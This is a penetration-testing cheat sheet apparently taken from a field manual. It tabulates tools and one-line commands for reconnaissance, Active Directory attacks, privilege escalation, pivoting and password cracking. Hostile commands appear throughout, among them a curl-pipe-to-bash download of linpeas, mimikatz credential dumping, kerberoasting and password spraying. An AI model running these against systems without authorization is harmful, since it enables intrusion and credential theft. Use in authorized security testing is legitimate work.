# Tool Index

One line per tool: what it's for, and the command you'd actually reach for. Full usage for each lives in the [Field Manual](../field-manual/README.md) phase pages — this is the lookup table.

## Recon

| Tool | Purpose | Canonical command |
| --- | --- | --- |
| rustscan | Fast full-port TCP sweep | `rustscan -a $TARGET -r 1-65535 -t 10000 --ulimit 6500 -- -Pn` |
| nmap | Service/version detection, NSE scripts | `nmap -sC -sV -vv -p $PORTS $TARGET` |
| feroxbuster | Recursive directory brute force | `feroxbuster -u http://$DOMAIN -w raft-medium-directories.txt` |
| gobuster | Directory/vhost/DNS brute force | `gobuster dir -u http://$DOMAIN -w big.txt` |
| ffuf | Fast fuzzing (dirs, vhosts, params) | `ffuf -u http://$DOMAIN/FUZZ -w wordlist.txt` |
| enum4linux-ng | SMB/null-session enumeration | `enum4linux-ng $TARGET` |
| whatweb | Web tech fingerprinting | `whatweb http://$DOMAIN` |

## Foothold

| Tool | Purpose | Canonical command |
| --- | --- | --- |
| searchsploit | Local Exploit-DB lookup | `searchsploit <service> <version>` |
| Metasploit | Exploit framework, listeners | `msfconsole -q` |
| msfvenom | Payload generation | `msfvenom -p <payload> LHOST=$HOST LPORT=$LPORT -f <fmt> -o out` |

## Web Exploitation

| Tool | Purpose | Canonical command |
| --- | --- | --- |
| Burp Suite | Intercepting proxy, repeater, intruder | — |
| sqlmap | Automated SQLi detection/exploitation | `sqlmap -u "http://$DOMAIN/page.php?id=1" --dbs --batch` |

## Active Directory

| Tool | Purpose | Canonical command |
| --- | --- | --- |
| NetExec (nxc) | SMB/AD enum and auth spraying (replaces crackmapexec) | `nxc smb $TARGET -u users.txt -p passwords.txt` |
| BloodHound + SharpHound/bloodhound-python | AD attack-path graphing | `bloodhound-python -u <user> -p <pass> -d <domain> -ns $TARGET -c All` |
| PowerView / PowerUp | In-memory AD enum + Windows privesc checks (PowerShell) | `Get-DomainUser \| select samaccountname` |
| Impacket | Kerberos/SMB attack toolkit (`GetUserSPNs.py`, `secretsdump.py`, `psexec.py`, ...) | `impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip $TARGET -request` |
| Rubeus | Windows-side Kerberos ticket ops | `.\Rubeus.exe kerberoast /outfile:hashes.txt` |
| certipy | AD CS enumeration and exploitation | `certipy find -u <user> -p <pass> -dc-ip $TARGET -vulnerable` |
| bloodyAD | ACL/ACE abuse from the CLI | `bloodyAD -u <user> -p <pass> -d <domain> --host $TARGET get writable` |
| kerbrute | Kerberos user enum / password spray | `./kerbrute passwordspray -d <domain> --dc $TARGET users.txt '<pass>'` |
| mimikatz | Windows credential extraction, DCSync, tickets | `sekurlsa::logonpasswords` |

## Post-Exploitation / PrivEsc

| Tool | Purpose | Canonical command |
| --- | --- | --- |
| linPEAS / winPEAS | Automated privesc enumeration | `curl -s http://$HOST:8080/linpeas.sh \| bash` |
| pspy | Monitor processes without root (catches cron) | `./pspy64` |
| GTFOBins / LOLBAS | Lookup: binary → privesc/shell-escape technique | gtfobins.github.io / lolbas-project.github.io |
| PrintSpoofer / GodPotato / JuicyPotato | SeImpersonatePrivilege → SYSTEM | `.\GodPotato.exe -cmd "cmd /c whoami"` |

## Pivoting

| Tool | Purpose | Canonical command |
| --- | --- | --- |
| chisel | TCP/SOCKS tunneling over HTTP | `./chisel server -p 8000 --reverse` |
| ligolo-ng | TUN-interface pivoting | `./proxy -selfcert -laddr 0.0.0.0:11601` |
| sshuttle | Transparent subnet-wide SSH tunnel | `sshuttle -r <user>@$PIVOT 172.16.1.0/24` |
| proxychains | Route arbitrary tools through a SOCKS proxy | `proxychains nmap -sT -Pn 172.16.1.10` |

## Password Cracking

| Tool | Purpose | Canonical command |
| --- | --- | --- |
| hashcat | GPU hash cracking | `hashcat -m 1000 hash.txt rockyou.txt` |
| John the Ripper | CPU hash cracking, format auto-detect | `john hash.txt --wordlist=rockyou.txt` |
| hydra | Online service brute force | `hydra -l <user> -P rockyou.txt ssh://$TARGET` |
| cewl | Build a targeted wordlist from a site's own text | `cewl http://$DOMAIN -d 3 -m 5 -o wordlist.txt` |

## Reporting

| Tool | Purpose |
| --- | --- |
| SysReptor | Finding/report drafting, CVSS calculator, PDF rendering |
| Obsidian | Live engagement notes during the test, from the template in [10 - Reporting](../field-manual/10-reporting.md) |
